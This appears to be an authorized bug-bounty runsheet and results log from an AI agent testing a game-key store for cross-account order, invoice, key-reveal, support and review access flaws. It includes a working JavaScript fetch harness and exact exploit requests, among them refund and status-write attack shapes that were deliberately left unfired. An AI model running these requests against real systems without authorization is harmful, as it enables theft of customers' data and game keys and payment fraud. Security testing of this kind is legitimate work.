# Runsheet: my-orders / support / product reviews, cross-account read+write + logic (Leads 2–5, 2026-12-15)

Status: **STAGED, nothing fired.** A rung fires only when the operator says "fire <rung>". Severity is not set here; the validator sets it.
Cards: `idor.md` (P2.1 swap-id, P3.1 deterministic confirm, Bypasses "check/use mismatch") + `business-logic-vulnerabilities.md`.
Arsenal: **M-0002** (action subpaths `/reveal/`, `/giftcard/`, `/activate/`, `process=update_status|order_mat` hang off `/en/my-orders/{id}/`, so each one gets its own swap even if the page read is scoped). **T-0013** (`cancel_preorder` and `order_mat` carry `order_id` in BOTH the path and the body, a check/use mismatch shape). **M-0007** is N/A: the only async create here is the support ticket (⛔, it contacts staff).
Sources (desk, zero traffic): `recon/authed-crawl-2026-12-15/out-20261215T121827Z/bodies/` (`js/…historyDetails.5ef5cf3cb759.js`, `js/…history.4b3c6b642af3.js`, `js/…payment.1b3f1dc78017.js`, `js/…product.60ff7cb56273.js`, `js/…contact.19bf51e0fb40.js`, `js/…ig-igv2-js-en.cd67538f2f51.js:69`, `html/…my-orders_190338557_.{2da6c335de22,6b52fcc96d29}.html`, `html/…my-orders_190338592_.957b1136c9bd.html`, `json/…my-orders_190338592_.c480fd4c3a2b.json`, `html/…support_.d9fe42d9f0d2.html`, `html/…23901-…126968d71ea1.html`), plus `params.tsv:899-968` and `verbs.tsv:11`.

## Floor flags (read before any fire)
1. **IDOR halt on record.** On 2026-12-10 the operator said "ignore all the idor in this app" (journal #19, notes.md:264-265), so the order cluster was halted, NOT refuted. Lead 1 (blog IDOR) was fired 2026-12-15 with operator authorization, and this staging was requested with new evidence (real order ids 190338557/190338592 now exist). **Get the operator's explicit OK that the halt is lifted for orders and reviews before any cross-account rung.**
2. **⛔ = never fire from this sheet.** That covers anything that moves money (refund, cancel, pay, retry), consumes or reveals an unrevealed key, or contacts staff (any `/en/support/` submit, reply, cancel or archive).
3. **📢 = publishes public content** (product reviews are public as soon as they are posted; A's 371963 is already listed publicly). There is **no customer delete for reviews**: only `delete_review_admin` exists and the server refuses it for customers (sibling finding-01, notes.md:129). Anything created is permanent, so cleanup = edit back. 📢 rungs need the operator's OK.
4. **PII in order JSON:** `ip` (the operator's IP), `p_pan` (masked), `p_transaction_id` and `promo_code`. The helpers below redact them and return a summary only. The recorder HAR still holds the full bodies, so scrub them before sharing.
5. **Auto-poll noise:** while an order is not final, the order page fires `update_status` every 5 s by itself (190338592 is status 0, not final). Park both windows on `/en/` or `/en/my-orders/` before firing, never on an order detail page.
6. One request per rung, with ≥5 s between fires. One object per endpoint proves the pattern. No id sweeps. Only order ids belonging to A or B. **Never touch review 252620**: it is a third-party review the crawl voted on.

## Ground truth (desk)
- **Status enum** (`ig-igv2-js-en.js:69`, `GlobalMixins.orderStatuses`): PENDING_PAYMENT 0 · DELIVERED 1 · CANCELLED 2 · REFUNDED 3 · WAITING_STOCK 4 · REFUSED 6 · CHARGEBACK 7 · PENDING_VERIFICATION 8 · REPLACED 9 · PREORDER 10 · PENDING_REFUND 12 · SOFT_CHARGEBACK 14 · POTENTIAL_FRAUD 15 · CHARGEBACK_REFUND 16 · AUTHORIZED 17 · PAYMENT_CAPTURED 18 · AUTHORIZATION_VOIDED 19 · REFUND_REQUESTED 20 · REFUND_REVERSED 21 · REFUND_FAILED 22 · RECAPTURE_PENDING 23.
- **A's objects (captured 12:24–12:25Z). LEADS.md has the labels swapped:**
  - **190338557** = status **6 REFUSED**, card via Adyen, `is_final_state:true`, `is_tracked:0`, `is_viewed:0`. It is a pack parent of **190338558–190338568** (children: `user_id` 33296479, status 6).
  - **190338592** = status **0 PENDING_PAYMENT**, PayPal, `is_final_state:false`.
  - R-sheet step O-0a re-reads both live.
- **A's reviews:** **371963** (`user_id` 33296479, `prod_id` **23901** HOT WHEELS Infinite Rush, `order_date:null`, `review:"asdasd"`, goods `[sad,dasda,asdas]`, bads `[sadasdas,sda,sadasdd]`, `votes_up_count:0`). It is publicly listed. A also has `has-already-reviewed=true` on 15505; that id was not captured.
- **B** = `ladnnin`/`adnnin`, uid **29394237**, nickname `admin`. B's orders are unknown and are read in step B-S1. B could not post blog comments (lead 1), so a B "can't write" refusal may be account-level, not authz (see R-2).
- **update_status** (`historyDetails.js:47`, `history.js:9`, `payment.js:20,28`):
  - Request: `POST /en/my-orders/{id}/` with `process=update_status&current_statuses=<int>&usid`.
  - Response: `{has_update, order{…full order incl. user_id, ip, p_pan, p_transaction_id, code (if revealed)…}, hasUserIdentity, hasSupportMessage}`.
  - The captured call (`current_statuses=0` on 592, whose status is 0) returned `has_update:true` plus the full order. So the client value is a comparator hint, and every call returns the order.
  - No client path writes a status. Write semantics are checked only as a side observation in O-0c.
- **Lead 3 form identified = `cancel_preorder`** (`historyDetails.js:12-17`; modal at `…190338557_…html:5208-5333`, opened only from the PREORDER card at :4228):
  - Request: `POST /en/my-orders/{id}/` with `process=cancel_preorder&refundReason=<'found cheaper on another site'|'doesnt want game anymore'|customReason>&refundMethod=<ewallet|platform>&order_id=<id>&usid`.
  - The UI says "This operation cannot be undone" and refunds "to my IG ewallet (instant)" or "to the original payment method"; the response updates the header ewallet balance.
  - **Classification: MOVES MONEY + IRREVERSIBLE → ⛔.** Its `order_id` sits in both the path and the body (T-0013 shape), and `refundMethod` is client-chosen against `restrict_ewallet_refund` / `restrict_platform_refund` (refund-method override logic). Both are recorded below and not fired.
- **Other per-order actions** (M-0002 siblings, `historyDetails.js` + order HTML):
  - `POST /en/my-orders/{id}/reveal/` with body **`hash=<usid>`** (no `usid` key) returns the key `{text|image,…}` and sets `is_viewed=1`.
  - `GET /en/my-orders/{id}/giftcard/` (UAG: `?order=download_giftcard`).
  - `GET /en/my-orders/{id}/activate/?modal=true` (keyless modal).
  - `POST /en/my-orders/{id}/` with `process=order_mat&order_id=<id>&usid` sets `is_tracked`. The client sends it only for DELIVERED/REPLACED/PREORDER.
  - `GET /en/my-orders/?order=download_invoice&order_id=<id>` and `?order=download_credit_note&order_id=<id>`: **id in the query on the listing route**, a different handler from the detail page.
  - `POST /en/feedback/` with `process=post&prod_id&order_id&nickname&post&rank&usid` (public "rate our service", delivered orders only).
- **Lead 4, support (`contact.js` + support HTML):**
  - The form is `POST /en/support/` (multipart) with `process=contact, order_id, contact_code_used, post, attachment, contact_tag, article_id, type, usid`. It creates a staff ticket: ⛔.
  - Non-submitting traffic:
    - `GET /en/support/?parent_article_id=<n>` and `?article_id=<n>&parent_article_id=<n>`: public knowledge-base JSON, no order input.
    - `?open-thread=<id>`: client-only DOM scroll.
  - The order `<select>` is server-rendered from the session; A's is empty (`window.user_orders = []`).
  - **The one non-submitting request that takes an order id:** `GET /en/support/?goto_article=0,930&preselectOrderId=<id>` (order page "Verify now", `…190338557_…html:4809`) and `GET /en/support/?preselectOrderId=<id>` (activation-help link, :4459).
  - There is no pre-upload, validation or lookup XHR.
- **Lead 5, reviews (`product.js:39-60`, product HTML):**
  - Create: `POST <product url>` with `action2=submit_review&prod_id&note_global(100|20)&review&review_goods[]&review_bads[]&usid`.
  - **Edit = the same plus hidden `review_id`** (rendered only when `window.userReview` ≠ null, `…126968d71ea1.html:6666-6675`).
  - Vote: `action2=review_vote&review_id&vote=up|down`. The client blocks own-review votes (`isOwn`) and double votes (`hasVotedPositively`); the server behaviour is unknown.
  - Delete: admin only (see floor flag 3).
  - Render: `v-safe-html` → `igSanitizeHtml`, which makes stored XSS **desk-refuted**, as in lead 1.
  - The "Game bought on IG" badge shows iff `review.order_date != null` (:6086-6091).

## Setup (both sides recorded)
1. A window: `CDP_PORT=9333 ./crawl.sh`. B window: `CRAWL_ID=b PROXY_PORT=8090 CDP_PORT=9334 ./crawl.sh`. Both profiles are already logged in.
2. Preflight (ig-authed-preflight):
   - A: `window.user.id==33296479`. B: `window.user.id==29394237`. Otherwise STOP.
   - Park both windows on `https://www.instant-gaming.com/en/my-orders/` (it has `meta[name=ig-usid]`, and the listing only polls orders <10 min old).
3. Fire as an in-page fetch: `CDP_PORT=<9333|9334> python3 -P recon/authed-crawl-2026-12-15/cdp.py eval '<P + rung JS>'`. Save each result to `evidence/orders-support-review-2026-12-15/<rung>.json`.
4. Common prefix **P** (paste before every rung). It redacts PII and returns summaries, not bodies:
```js
const U=document.querySelector('meta[name=ig-usid]').content, O=location.origin;
const H={'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8','X-Requested-With':'XMLHttpRequest'};
const RED=['ip','p_pan','p_transaction_id','promo_code','gift_email','email'];
const SAFE=j=>JSON.parse(JSON.stringify(j,(k,v)=>RED.includes(k)&&v!=null?'[R]':(k==='text'&&typeof v==='string'?'[R len'+v.length+' ..'+v.slice(-4)+']':v)));
const SUM=o=>o&&{order_id:o.order_id,user_id:o.user_id,status:o.status,final:o.is_final_state,tracked:o.is_tracked,viewed:o.is_viewed,code:o.code?SAFE(o.code):undefined,packs:(o.pack_orders||[]).map(p=>p.order_id)};
const post=(url,pairs,withUsid=true)=>{const b=new URLSearchParams(pairs);if(withUsid)b.append('usid',U);return fetch(url,{method:'POST',credentials:'include',headers:H,body:b}).then(async r=>{const t=await r.text();let j=null;try{j=JSON.parse(t)}catch(e){}return{status:r.status,url:r.url,redirected:r.redirected,ct:r.headers.get('content-type'),len:t.length,json:j?(j.order?{...SAFE(j),order:SUM(j.order)}:SAFE(j)):null,head:j?null:t.replace(/\s+/g,' ').slice(0,160)}})};
const get=(url,needle)=>fetch(url,{credentials:'include'}).then(async r=>{const t=await r.text();const m=t.match(/window\.order = (\{.*\});/);let o=null;try{o=m?JSON.parse(m[1]):null}catch(e){}return{status:r.status,url:r.url,redirected:r.redirected,ct:r.headers.get('content-type'),len:t.length,title:(t.match(/<title>([^<]*)/)||[])[1]||null,order:SUM(o),hits:needle?t.split(String(needle)).length-1:undefined}});
const P23901=O+'/en/23901-buy-hot-wheels-infinite-rush-pc-xbox-series-x-s-microsoft-store/';
const RVB=u=>fetch(u,{credentials:'include'}).then(r=>r.text()).then(t=>{const m=t.match(/window\.userReview = (null|\{.*\});/);const r=m&&m[1]!=='null'?JSON.parse(m[1]):null;return r&&{id:r.id,uid:r.user_id,prod:r.prod_id,review:r.review,goods:r.review_goods,bads:r.review_bads,pos:r.is_positive,note:r.note,up:r.votes_up_count,upd:r.review_updated_at,order_date:r.order_date}});
```

## Lead 2: orders (read first, then action subpaths, then the reverse direction)

| Rung | Side | Request (after `P`) | Oracle (written before the fire) | Refute | Next |
|---|---|---|---|---|---|
| **O-0a** baseline | A | `Promise.all([get(O+'/en/my-orders/190338592/'),get(O+'/en/my-orders/190338557/')])` | 200, `order.user_id==33296479`; record live `status` for both | not 200 → session or route problem, STOP | O-0b |
| **O-0b** own update_status | A | `post(O+'/en/my-orders/190338592/',{process:'update_status',current_statuses:'0'})` | 200 JSON, `order.order_id==190338592 && order.user_id==33296479` (matches the captured shape) | non-JSON → shape changed; re-derive from the bundle | O-0c |
| **O-0c** write-semantics side probe (own, final order) | A | `post(O+'/en/my-orders/190338557/',{process:'update_status',current_statuses:'99'})` then `get(O+'/en/my-orders/190338557/')` | readback `order.status` **still 6** → comparator only, "update_status write" REFUTED | readback `status==99` → **the server writes the client status**. STOP everything and hand to the operator (O-X4 is the ⛔ escalation) | O-1 |
| **O-1** ⭐ cross-account page read | B | `get(O+'/en/my-orders/190338592/')` | 200 **and** `order.user_id==33296479 && order.order_id==190338592` → B reads A's order | redirect to `/en/my-orders/`, 404/"Oops", or `order==null` | O-2 (always, see M-0002) |
| **O-2** ⭐ cross-account update_status (M-0002 action verb) | B | `post(O+'/en/my-orders/190338592/',{process:'update_status',current_statuses:'0'})`. The body is byte-identical to O-0b; the only variable is the session | JSON `order.user_id==33296479 && order.order_id==190338592` → B reads A's full order (IP, masked PAN, txn id, redacted here) | error JSON / HTML / `order` missing / `order.user_id==29394237` | CONFIRM → STOP reading 592 (one object). Then O-4 |
| **O-3** on_block: pack child | B | only if O-1 **and** O-2 refute: `post(O+'/en/my-orders/190338558/',{process:'update_status',current_statuses:'6'})` | `order.user_id==33296479` → child rows loaded by `pack_order_id` skip the ownership check | same refusal as O-2 | O-4 |
| **O-4a** reveal, own control | A | `post(O+'/en/my-orders/190338557/reveal/',{hash:U},false)` | 557 is REFUSED, so no key exists. Expected: error JSON → record its exact text as **E_A** | 2xx with a `text`/`image` → STOP (unexpected key on a refused order) | O-4b |
| **O-4b** reveal on A's order (inference only) | B | `post(O+'/en/my-orders/190338557/reveal/',{hash:U},false)` | response **== E_A** → the reveal handler loaded A's order without an ownership check (state error reached). This is not a finding by itself; it **gates O-8c** | a distinct not-found/forbidden error → reveal is owner-scoped; skip O-8c | O-5 |
| **O-5** giftcard subpath | A then B | A: `get(O+'/en/my-orders/190338557/giftcard/','190338557')`, then B: the same URL | gate: A-own returns 200 with `hits>0`. Then B 200 with `hits>0` → cross-account giftcard page | A-own is non-200 → uninformative on these objects; carried to O-8 | O-6 |
| **O-6** invoice (query id on the listing route) | A then B | A: `get(O+'/en/my-orders/?order=download_invoice&order_id=190338557')`, then B: the same | gate: A-own `ct` contains `pdf`. Then B `ct` pdf and `len`≈A's → B downloads A's invoice (billing PII) | A-own is not a PDF → uninformative; carried to O-8d | O-7 |
| **O-7** order_mat path≠body (T-0013, low) | A then B | A: `post(O+'/en/my-orders/190338557/',{process:'order_mat',order_id:'190338557'})` | gate: `success:true`. Else STOP O-7 (the server needs a delivered order; uninformative). If it succeeds, B: `post(O+'/en/my-orders/<B_ANY>/',{process:'order_mat',order_id:'190338592'})`, then A `get(…/190338592/)` `order.tracked` null→1 = cross-account write via body id | gate fails / B gets an error / 592 is unchanged | O-8 |

**Reverse direction (A attacks B's object; the ceiling is key disclosure).** It uses B's real delivered orders (operator-owned).

| Rung | Side | Request | Oracle | Refute | Next |
|---|---|---|---|---|---|
| **B-S1** own read (setup) | B | on `/en/my-orders/`: `window.orders.map(o=>({id:o.order_id,st:o.status,final:o.is_final_state,viewed:o.is_viewed})).slice(0,40)` | pick **ONE** order with `st==1` **and** `viewed==1` (key already revealed by B, so reading it changes no state) → **B_DEL**, plus any B order → **B_ANY** (for O-7). If `viewed` is absent from the listing, read it from B's own `get(O+'/en/my-orders/<id>/')` | no delivered+revealed B order → O-8c/O-8d/S-2 are UNREACHED. **Never use an unrevealed one** (O-X5) | O-8a |
| **O-8a** cross-account page read | A | `get(O+'/en/my-orders/'+B_DEL+'/')` | `order.user_id==29394237` (and `order.code` present → key in page; masked by `SAFE`) | redirect/404 | O-8b |
| **O-8b** ⭐ update_status on B's delivered order | A | `post(O+'/en/my-orders/'+B_DEL+'/',{process:'update_status',current_statuses:'1'})` | `order.user_id==29394237`; **`order.code` present → B's game key returned to A** (compare only `len` and the last 4 chars with B's own view) | refusal as in O-2 | STOP on confirm. O-8c only if O-8b refuted and O-4b == E_A |
| **O-8c** ⭐ reveal subpath on B's revealed order | A | `post(O+'/en/my-orders/'+B_DEL+'/reveal/',{hash:U},false)` | JSON carrying `text`/`image` whose `len` and last 4 match B's own view → **cross-account key read**. One fire, then STOP | error / forbidden | O-8d |
| **O-8d** invoice / giftcard on B's order | A | `get(O+'/en/my-orders/?order=download_invoice&order_id='+B_DEL)` and `get(O+'/en/my-orders/'+B_DEL+'/giftcard/',String(B_DEL))` | invoice: `ct` pdf (B's billing name/address; keep only `len`+`ct`, save nothing else). giftcard: 200 `hits>0` | non-PDF / redirect | Lead 4 S-1 |

**Lead 2 ⛔ (recorded for the report; NOT fired):**
- **O-X1** cross-account `cancel_preorder`: B `POST /en/my-orders/<A_id>/` with `process=cancel_preorder&refundReason=doesnt want game anymore&refundMethod=ewallet&order_id=<A_id>&usid`. ⛔ Refund = money movement, irreversible ("cannot be undone").
- **O-X2** T-0013 path/body mismatch: B posts to its OWN path `/en/my-orders/<B_id>/` with body `order_id=<A_id>`. ⛔ Same reason.
- **O-X3** refund-method override: `refundMethod=ewallet` on an order with `restrict_ewallet_refund:true` would turn a card or PayPal payment into instant IG-wallet credit. ⛔ Money.
- **O-X4** status write to DELIVERED (`current_statuses=1`) on a REFUSED/PENDING order. It is reachable only if O-0c shows a write, and it means goods without payment. ⛔ Operator-only decision.
- **O-X5** reveal on an **unrevealed** delivered order flips `is_viewed`, so the owner loses refund eligibility. ⛔ Irreversible.
- **O-X6** keyless activation beyond the `?modal=true` GET consumes the key on an account. ⛔
- **O-X7** cross-account `POST /en/feedback/` with `order_id=<B_DEL>` from A. 📢 It publishes on the public `/en/feedback/` page and flips B's `has_feedback`. Operator decision only, after the O-8 results.

## Lead 3: the `reason` ×3 form
Desk result only (above): it is `cancel_preorder`, and it **moves money and is irreversible → no fire-able rung.** Its authz shapes are O-X1 to O-X3. It also needs a PREORDER (status 10) object, which neither account is known to have.

## Lead 4: support (non-submitting only)

| Rung | Side | Request | Oracle | Refute | Next |
|---|---|---|---|---|---|
| **S-0** own baseline | A | `Promise.all([get(O+'/en/support/?goto_article=0,930&preselectOrderId=190338592','190338592'),get(O+'/en/support/?preselectOrderId=190338557','190338557')])` | records whether a preselected **own** order renders at all (`hits`) | `hits==0` on both: expected, since A has no eligible orders (`user_orders=[]`). A→A gives nothing; go to S-1 | S-1 |
| **S-1** B-own baseline | B | `get(O+'/en/support/?preselectOrderId='+B_DEL,String(B_DEL))` | `hits>0` (B's own order listed/selected) = the param renders | `hits==0` → the param renders nothing even for the owner → **lead 4 UNREACHED, close** | S-2 |
| **S-2** ⭐ foreign preselect | A | `get(O+'/en/support/?preselectOrderId='+B_DEL,String(B_DEL))` (then the `goto_article=0,930&` variant only if this one gives `hits==0`) | `hits>0` in A's page → B's order (product/date/price) rendered into A's support form | `hits==0` / identical to A's no-param page | STOP |

**Lead 4 ⛔:**
- **S-X1** submitting `/en/support/` with `order_id=<foreign>` (the M-0007 "create skips the check, staff reader shows the foreign order" shape). ⛔ It creates a real staff ticket on the bug-bounty intake channel.
- **S-X2** thread reply/cancel/archive by thread id. ⛔ No thread exists, and creating one contacts staff.
- **S-X3** attachment type/content checks. ⛔ Reachable only through submit.

## Lead 5: product reviews (📢 = publishes)

| Rung | Side | Request | Oracle | Refute | Next |
|---|---|---|---|---|---|
| **R-0** snapshot | A + B | A: `RVB(P23901)` (also `RVB(O+'/en/15505-buy-grand-theft-auto-vi-xbox-series-x-s-microsoft-store/')` to learn A's 2nd review id). B: `RVB(P23901)` | A: `id==371963, uid==33296479`; save the full snapshot (used for cleanup). B: `null` (no B review on 23901) | A `null` → review gone, lead 5 UNREACHED | R-1 |
| **R-1** 📢 own-edit control | A | `post(P23901,[['action2','submit_review'],['review_id','371963'],['prod_id','23901'],['note_global','100'],['review','igqa-A-own-edit'],['review_goods[]',''],['review_bads[]','']])` | `success:true` and `RVB` `id==371963 && review=='igqa-A-own-edit'` (edited in place) | error, or a new id → the edit shape differs; re-derive before R-2 | R-2 |
| **R-2** ⭐📢 cross-account edit | B | the same pairs from B with `review:'igqa-B-xedit'` | A's `RVB(P23901)`: `id==371963 && uid==33296479 && review=='igqa-B-xedit'` → **B rewrote A's public review** | (a) error text naming ownership/not found → REFUTED. (b) `success:true` but B's `RVB` is now non-null with `uid==29394237` → the server ignored `review_id` and created a B review (REFUTED, and B can post: positive control). Cleanup B's review to `.`. (c) a generic error → ambiguous (B may be restricted like on comments); R-2b decides | STOP on confirm (one object). Then R-4 |
| **R-2b** 📢 B positive control (only if R-2 = c) | B | `post(P23901,[['action2','submit_review'],['prod_id','23901'],['note_global','100'],['review','igqa-B-own'],['review_goods[]',''],['review_bads[]','']])` | `success:true` → B can review, so R-2's refusal was authz → R-2 REFUTED | the same error → B is account-restricted, so R-2 is UNREACHED (needs another account, as in lead 1) | R-3 or R-4 |
| **R-3** on_block: duplicate `review_id` (check/use mismatch) | B | only if R-2b succeeded (B now owns review **Bid**): `post(P23901,[['action2','submit_review'],['review_id',Bid],['review_id','371963'],['prod_id','23901'],['note_global','100'],['review','igqa-B-hpp'],['review_goods[]',''],['review_bads[]','']])` | A's `RVB` `review=='igqa-B-hpp'` → the check reads the first id, the write uses the last | B's own review changes instead / error | R-4 |
| **R-4** self-vote (logic, low; irreversible +1 on our own review) | A | `post(P23901,{action2:'review_vote',review_id:'371963',vote:'up'})` | `success:true` and `RVB.up` 0→1 → the server lacks the client-only `isOwn` check | `success:false` | R-5 |
| **R-5** vote stacking (logic, low) | B | fire `post(P23901,{action2:'review_vote',review_id:'371963',vote:'up'})` **twice**, ≥5 s apart (the 2nd fire is the variable) | after the 2nd fire, A's `RVB.up` has risen by 2 from B → one user can stack helpful-votes (moves reviews into the "best" block) | 2nd fire `success:false`, count +1 only | cleanup |
| **R-6** optional, operator decision: `note_global` out of enum | A | the R-1 pairs with `note_global:'1000'` and `review:'igqa-A-note'` | `RVB.note`/`pos` or the product aggregate shift → the server takes an unbounded rating. ⚠ This touches a **public product aggregate**: restore `note_global=100` immediately | clamped/rejected | cleanup |

- **Cleanup (A):** re-submit 371963 with the R-0 snapshot (`review`, goods, bads, `note_global=100`). Any B review created in R-2(b)/R-2b/R-3 gets edited to `review:'.'` with empty pros/cons, since it cannot be deleted; record it as a permanent residual. Votes from R-4/R-5 cannot be undone; they are on our own review only.
- **Review XSS:** desk-refuted (`v-safe-html`→`igSanitizeHtml`), so no rung is staged. **Review-without-purchase:** by design. Reviews post without an order, and the "bought on IG" badge needs `order_date`. A's 371963 already shows `order_date:null` even though A's REFUSED order 557 contains 23901, so a refused order does not earn the badge. No rung.

## Blocked-response plan (one single-variable follow-up per likely control)
- **Order loader scoped by session** (O-1/O-2 refuse) → O-3 (pack child id), then O-4b/O-5/O-6 (sibling handlers: reveal, giftcard, listing-route invoice), per M-0002. If every one returns a distinct owner error → order family CLOSED.
- **Reveal owner-scoped** (O-4b distinct error) → no further reveal variant. Dead.
- **Review looked up by (session user, prod_id)** (R-2 creates B's own review) → R-3 duplicate `review_id`. If that is also refused → reviews CLOSED.
- **Preselect filtered to the session's eligible orders** (S-2 `hits==0`) → no other non-submitting carrier exists. Lead 4 CLOSED.

## Stop / floor
- Objects touched: A's 190338557/190338592 (+ child 190338558 in O-3 only), A's review 371963, B's B_DEL/B_ANY, and our `igqa-*` markers. Nothing else, no id arithmetic, no sweeps.
- A confirmed read stops at the first redacted record. A confirmed write stops at one marker.
- Every ⛔ row stays unfired. 📢 rows need the operator's OK first.
- Write-back after the fire: `hunt-memory/journal.jsonl` (card idor / business-logic), notes.md, MEMORY.md, and the arsenal M-0002/T-0013 `## Live results` rows.

## RESULTS
(empty, not fired)

## RESULTS (fired 2026-12-15 by Claude in recorded windows A/B; operator instruction today "RUN ALL", which supersedes the 2026-12-10 "ignore all the idor" halt)
Evidence: `evidence/orders-support-review-2026-12-15/*.json` (PII-redacting prefix) + `evidence/orders-update-status-2026-12-15/` + recorded HARs for windows A/B.

| Rung | Result | Disposition |
|---|---|---|
| O-1 / O-2 (fired earlier as L2-R1/R3) | B → A's 190338592 POST update_status 404, GET page 404; body `order_id/orderId/id` override ignored | REFUTED |
| O-3 pack child | B → 190338558 update_status → 404 | REFUTED |
| O-0c write semantics | A own 557 `current_statuses=99` → readback status still 6 | REFUTED (update_status is read-only) |
| O-4a / O-4b reveal | A own → `{"error":"empty"}`; B on A's 557 → `{"error":"wrong order"}` | REFUTED (owner-scoped); O-8c not fired |
| B-S1 | B_DEL = 175040813 (status 1, final, viewed) | setup |
| S-1 / S-2 preselectOrderId | B own hits=1; A with B's id hits=0 | REFUTED |
| O-8d invoice | B own → 200 application/pdf (78882 B); A with B's id → 404 "Oops" | REFUTED |
| R-0 … R-5 reviews | A's 371963 no longer exists (`window.userReview=null`, 0 hits; probably removed by moderation). Re-running means creating new permanent public reviews that IG moderators process | UNREACHED (not created on purpose) |
| ⛔ O-X*, S-X*, cancel_preorder (lead 3), O-5, O-6 on A, O-7, R-6 | not fired (money / irreversible / staff contact / low) | — |
